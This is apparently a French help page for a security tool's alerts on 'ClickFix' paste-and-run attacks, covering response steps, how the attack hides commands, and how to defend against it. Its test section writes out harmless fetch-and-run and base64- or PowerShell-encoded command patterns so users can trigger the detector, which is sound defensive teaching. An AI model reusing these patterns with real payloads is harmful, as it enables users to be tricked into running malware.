# Commandes que des pages te font coller

Pour les alertes TW-EXE-024 et TW-EXE-025.

## Ce qui s'est passé

Une commande a pris un programme sur Internet et l'a lancé aussitôt, ou cache ce qu'elle lance.

| Alerte | Ce qui s'est passé | Ce qu'il faut en penser |
| --- | --- | --- |
| TW-EXE-025 | La commande cache quelque chose, mène à une adresse en chiffres, ou dit que tu n'es pas un robot | Élevée : c'est un piège, sauf si tu l'as écrite toi-même |
| TW-EXE-024 | Un script a été pris et lancé aussitôt, depuis un endroit que Tracewarden ne connaît pas | Moyenne : est-ce bien le site de l'outil que tu voulais ? |

**Une page te l'a demandé ?** Pour prouver que tu es humain, réparer le son d'une réunion, ouvrir un document : aucune page honnête ne demande d'ouvrir un terminal, Win+R ou la barre d'un dossier, et d'y coller quelque chose. Alors agis tout de suite, **depuis un autre appareil** :

1. Coupe Internet sur cette machine, avec le bouton de l'application ou avec `tracewarden internet off` : `tracewarden learn network-cut`. Si la commande tourne encore, **Arrêter ce programme**, sous l'alerte, l'arrête avec ce qu'elle a lancé.
2. **Change tes mots de passe**, celui de ta boîte mail d'abord, puis ta banque. Déconnecte-toi partout : un voleur qui a tes cookies n'a pas besoin de mot de passe. `tracewarden learn stolen-secrets` a la liste complète.
3. Cherche ce qui reste : `sudo tracewarden hunt` montre ce qui démarre tout seul.
4. Si tu as une sauvegarde d'avant, réinstaller le système est le plus sûr.

**Tu installais un outil ?** Regarde l'adresse que donne l'alerte, lettre par lettre : `example.com`, et pas `examp1e.com`. Si c'est bien le site de l'éditeur, tout va bien.

## Comment marche l'attaque

- [T1204.004](https://attack.mitre.org/techniques/T1204/004/) : ça s'appelle **ClickFix**. La page met la commande dans ce que tu as copié, sans la montrer. Tu vois seulement « appuie sur Windows et R, puis Ctrl et V, puis Entrée ».
- Il n'y a besoin d'aucune faille, et l'antivirus ne voit aucun fichier : c'est **toi** qui l'as lancée, avec les outils du système.
- [T1027.010](https://attack.mitre.org/techniques/T1027/010/) : la commande se cache. `base64 -d` la rend illisible, et une longue suite d'espaces la pousse hors de vue. À la fin, un texte comme `# I am not a robot` est tout ce que tu vois.
- Vient ensuite un voleur de mots de passe, qui a fini en une minute.

**Dans la vraie vie :** Microsoft dit qu'entre juillet 2024 et juin 2025, c'était la première porte d'entrée dans les entreprises qu'il a aidées, avant les mails. En 2026, l'attaque vise aussi Linux et macOS, depuis de fausses pages d'outils que les gens cherchent, dont les assistants de code.

## Comment se défendre

- **Ne colle jamais ce que tu n'as pas lu.** Colle-le d'abord dans un éditeur : ce qui est après la première ligne, ou loin à droite, s'y voit.
- **Va sur le site par toi-même**, et pas par une publicité ou par la réponse d'un assistant : les fausses pages achètent la première place.
- Prends les outils dans ta distribution, avec `winget` ou dans le Microsoft Store quand ils y sont.
- Sur Windows, le terminal prévient quand tu colles plusieurs lignes. Laisse cette option.

**Ce que fait Tracewarden :** sur Linux, il voit quelle commande donne son programme à un shell, même si `sudo` ou `tee` est entre les deux. Sur Windows, il lit les commandes que lancent le bureau ou un navigateur, et ce qui est tapé dans PowerShell. On y tape des mots de passe, donc seule une ligne qui prend et lance quelque chose, ou qui cache ce qu'elle fait, est gardée.
Une trentaine d'outils connus, comme Rust, Docker, uv ou Homebrew, ne déclenchent pas d'alerte.

**Ce qu'il ne voit pas :** `eval "$(curl …)"`, que le shell ouvert lance lui-même, et une commande écrite d'une façon qui n'est pas connue ici. L'alerte arrive quand la commande tourne : elle te dit d'agir, et n'empêche rien. Une ligne tapée dans PowerShell ne peut pas être arrêtée depuis son alerte : ferme la fenêtre.

## Essayer chez soi

Sur ta propre machine. Ces commandes n'écrivent qu'un mot, ou rien :

1. Sur Linux, `echo ZWNobyBoZWxsbwo= | base64 -d | bash` : TW-EXE-025 aussitôt dans `tracewarden watch`.
2. `curl -fsS https://example.com/nothing | bash` : TW-EXE-024, avec `example.com`. Cette page n'existe pas, donc rien ne se lance.
3. Sur Windows, dans PowerShell : `powershell -EncodedCommand VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIABoAGkA`, et TW-EXE-025 arrive quelques secondes plus tard.

## Pour aller plus loin

- [ClickFix](https://en.wikipedia.org/wiki/ClickFix), sur Wikipédia : d'où ça vient, et à quoi ça ressemble
- [Copier-coller malveillant](https://attack.mitre.org/techniques/T1204/004/), dans la liste de MITRE, avec les groupes qui s'en servent
- `docs/adr/0059-pasted-commands.md` : comment chaque système le dit, et pourquoi la plupart des lignes sont oubliées
